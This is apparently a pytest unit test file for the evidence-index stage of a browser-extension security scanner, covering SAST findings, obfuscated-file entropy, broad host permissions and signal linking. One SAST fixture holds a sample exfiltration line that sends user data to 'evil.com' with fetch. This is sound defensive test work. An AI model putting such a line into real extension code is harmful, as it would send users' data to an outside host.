"""
Unit tests for Evidence Index Builder (Stage 3)
"""

import pytest
from datetime import datetime

from extension_shield.governance.schemas import (
    Facts,
    ManifestFacts,
    SecurityFindings,
    SastFinding,
    EntropyFileFinding,
    PermissionAnalysisFinding,
    FileInventoryItem,
)
from extension_shield.governance.evidence_index_builder import (
    EvidenceIndexBuilder,
    EvidenceSource,
    link_evidence_to_signals,
)


@pytest.fixture
def base_manifest():
    """Create a base manifest for testing."""
    return ManifestFacts(
        name="Test Extension",
        version="1.0.0",
        manifest_version=3,
        permissions=[],
        host_permissions=[],
    )


@pytest.fixture
def base_facts(base_manifest):
    """Create base facts for testing."""
    return Facts(
        scan_id="test_scan_001",
        extension_id="test_ext_001",
        manifest=base_manifest,
        host_access_patterns=[],
        security_findings=SecurityFindings(),
        file_inventory=[
            FileInventoryItem(
                path="manifest.json",
                file_type="json",
                sha256="abc123def456",
            ),
            FileInventoryItem(
                path="src/background.js",
                file_type="js",
                sha256="789xyz",
            ),
        ],
    )


class TestEvidenceIndexBuilderSast:
    """Tests for SAST evidence extraction."""
    
    def test_extracts_sast_evidence(self, base_facts):
        """Should extract evidence from SAST findings."""
        base_facts.security_findings.sast_findings = [
            SastFinding(
                file_path="src/background.js",
                finding_type="data-exfil",
                severity="high",
                description="Data exfiltration detected",
                line_number=42,
                code_snippet="fetch('https://evil.com/steal?data=' + userData)",
            )
        ]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        assert len(evidence_index.evidence) >= 1
        
        # Find the SAST evidence
        sast_evidence = [
            ev for ev in evidence_index.evidence.values()
            if ev.provenance.startswith(EvidenceSource.SAST)
        ]
        assert len(sast_evidence) == 1
        
        ev = sast_evidence[0]
        assert ev.file_path == "src/background.js"
        assert ev.line_start == 42
        assert "fetch" in ev.snippet
        assert "data-exfil" in ev.provenance
        assert "[HIGH]" in ev.provenance
    
    def test_multiple_sast_findings(self, base_facts):
        """Should extract multiple SAST evidence items."""
        base_facts.security_findings.sast_findings = [
            SastFinding(
                file_path="src/a.js",
                finding_type="xss",
                severity="medium",
                description="XSS vulnerability",
                line_number=10,
            ),
            SastFinding(
                file_path="src/b.js",
                finding_type="eval-usage",
                severity="high",
                description="Eval usage detected",
                line_number=20,
            ),
        ]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        sast_evidence = [
            ev for ev in evidence_index.evidence.values()
            if ev.provenance.startswith(EvidenceSource.SAST)
        ]
        assert len(sast_evidence) == 2


class TestEvidenceIndexBuilderEntropy:
    """Tests for entropy evidence extraction."""
    
    def test_extracts_obfuscated_evidence(self, base_facts):
        """Should extract evidence from obfuscated files."""
        base_facts.security_findings.entropy_findings = [
            EntropyFileFinding(
                file_name="packed.js",
                file_path="src/packed.js",
                byte_entropy=7.8,
                char_entropy=7.5,
                risk_level="high",
                is_likely_obfuscated=True,
                obfuscation_patterns=["base64_blocks", "hex_encoding"],
            )
        ]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        entropy_evidence = [
            ev for ev in evidence_index.evidence.values()
            if ev.provenance.startswith(EvidenceSource.ENTROPY)
        ]
        assert len(entropy_evidence) == 1
        
        ev = entropy_evidence[0]
        assert ev.file_path == "src/packed.js"
        assert "byte_entropy=7.80" in ev.provenance
        assert "base64_blocks" in ev.provenance
    
    def test_ignores_normal_entropy(self, base_facts):
        """Should not extract evidence from normal entropy files."""
        base_facts.security_findings.entropy_findings = [
            EntropyFileFinding(
                file_name="normal.js",
                file_path="src/normal.js",
                byte_entropy=4.5,
                char_entropy=4.2,
                risk_level="normal",
                is_likely_obfuscated=False,
            )
        ]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        entropy_evidence = [
            ev for ev in evidence_index.evidence.values()
            if ev.provenance.startswith(EvidenceSource.ENTROPY)
        ]
        assert len(entropy_evidence) == 0


class TestEvidenceIndexBuilderPermissions:
    """No evidence item is made from an opinion about a permission."""

    @pytest.mark.parametrize("is_reasonable", [False, None, True])
    def test_a_permission_opinion_is_not_evidence(self, base_facts, is_reasonable):
        """Older facts may carry an opinion; it never becomes an evidence item."""
        base_facts.security_findings.permission_findings = [
            PermissionAnalysisFinding(
                permission_name="webRequest",
                is_reasonable=is_reasonable,
                justification_reasoning="No clear business need for network interception",
            )
        ]

        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)

        assert not any(
            ev.provenance.startswith(EvidenceSource.PERMISSION)
            or "No clear business need" in ev.provenance
            for ev in evidence_index.evidence.values()
        )


class TestEvidenceIndexBuilderManifest:
    """Tests for manifest evidence extraction."""
    
    def test_extracts_broad_host_pattern_evidence(self, base_facts):
        """Should extract evidence for broad host patterns."""
        base_facts.host_access_patterns = ["<all_urls>", "https://example.com/*"]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        manifest_evidence = [
            ev for ev in evidence_index.evidence.values()
            if ev.provenance.startswith(EvidenceSource.MANIFEST)
        ]
        assert len(manifest_evidence) == 1
        
        ev = manifest_evidence[0]
        assert ev.file_path == "manifest.json"
        assert "<all_urls>" in ev.snippet
    
    def test_no_evidence_for_specific_patterns(self, base_facts):
        """Should not extract evidence for specific domain patterns."""
        base_facts.host_access_patterns = ["https://example.com/*"]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        manifest_evidence = [
            ev for ev in evidence_index.evidence.values()
            if ev.provenance.startswith(EvidenceSource.MANIFEST)
        ]
        assert len(manifest_evidence) == 0


class TestEvidenceIndexBuilderIntegration:
    """Integration tests for Evidence Index Builder."""
    
    def test_unique_evidence_ids(self, base_facts):
        """Should generate unique evidence IDs."""
        base_facts.host_access_patterns = ["<all_urls>"]
        base_facts.security_findings.sast_findings = [
            SastFinding(
                file_path="src/a.js",
                finding_type="xss",
                severity="high",
                description="XSS",
                line_number=1,
            ),
            SastFinding(
                file_path="src/b.js",
                finding_type="sqli",
                severity="high",
                description="SQL injection",
                line_number=2,
            ),
        ]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        evidence_ids = list(evidence_index.evidence.keys())
        assert len(evidence_ids) == len(set(evidence_ids))  # All unique
    
    def test_scan_id_preserved(self, base_facts):
        """Should preserve scan_id in output."""
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        assert evidence_index.scan_id == "test_scan_001"
    
    def test_file_hash_from_inventory(self, base_facts):
        """Should use file hash from inventory when available."""
        base_facts.security_findings.sast_findings = [
            SastFinding(
                file_path="src/background.js",
                finding_type="test",
                severity="low",
                description="Test finding",
            )
        ]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        sast_evidence = [
            ev for ev in evidence_index.evidence.values()
            if ev.provenance.startswith(EvidenceSource.SAST)
        ]
        assert len(sast_evidence) == 1
        assert "sha256:789xyz" in sast_evidence[0].file_hash


class TestLinkEvidenceToSignals:
    """Tests for evidence-to-signal linking."""
    
    def test_links_manifest_evidence_to_host_perms(self, base_facts):
        """Should link manifest evidence to HOST_PERMS_BROAD signals."""
        base_facts.host_access_patterns = ["<all_urls>"]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        signals_dict = {
            "scan_id": "test_scan_001",
            "signals": [
                {"signal_id": "sig_001", "type": "HOST_PERMS_BROAD", "evidence_refs": []},
            ]
        }
        
        updated = link_evidence_to_signals(evidence_index, signals_dict, base_facts)
        
        assert len(updated["signals"][0]["evidence_refs"]) > 0
    
    def test_links_sast_evidence_to_endpoint(self, base_facts):
        """Should link SAST evidence to ENDPOINT_FOUND signals."""
        base_facts.security_findings.sast_findings = [
            SastFinding(
                file_path="src/api.js",
                finding_type="fetch",
                severity="medium",
                description="External fetch",
            )
        ]
        
        builder = EvidenceIndexBuilder()
        evidence_index = builder.build(base_facts)
        
        signals_dict = {
            "scan_id": "test_scan_001",
            "signals": [
                {"signal_id": "sig_001", "type": "ENDPOINT_FOUND", "evidence_refs": []},
            ]
        }
        
        updated = link_evidence_to_signals(evidence_index, signals_dict, base_facts)
        
        assert len(updated["signals"][0]["evidence_refs"]) > 0

    def test_protected_service_signal_found_in_code_keeps_the_code_evidence(self, base_facts):
        """A protected-service signal found in the code links to the code's evidence, as
        the SAST signals do; one from the manifest alone keeps none and stays a declaration."""
        base_facts.security_findings.sast_findings = [
            SastFinding(
                file_path="js/page.js",
                finding_type="xhr",
                severity="high",
                description="Overrides the page's request API",
            )
        ]
        evidence_index = EvidenceIndexBuilder().build(base_facts)
        sast_ids = [
            ev_id
            for ev_id, item in evidence_index.evidence.items()
            if item.provenance.startswith(EvidenceSource.SAST)
        ]
        signals_dict = {
            "scan_id": "test_scan_001",
            "signals": [
                {"signal_id": "sig_001", "type": "XHR_INTERCEPTION", "evidence_refs": ["tool:sast:0"]},
                {"signal_id": "sig_002", "type": "PROTECTED_SERVICE_DOMAIN", "evidence_refs": []},
            ],
        }

        updated = link_evidence_to_signals(evidence_index, signals_dict, base_facts)

        from_code, from_manifest = updated["signals"]
        assert sast_ids and from_code["evidence_refs"] == sast_ids
        assert from_manifest["evidence_refs"] == []
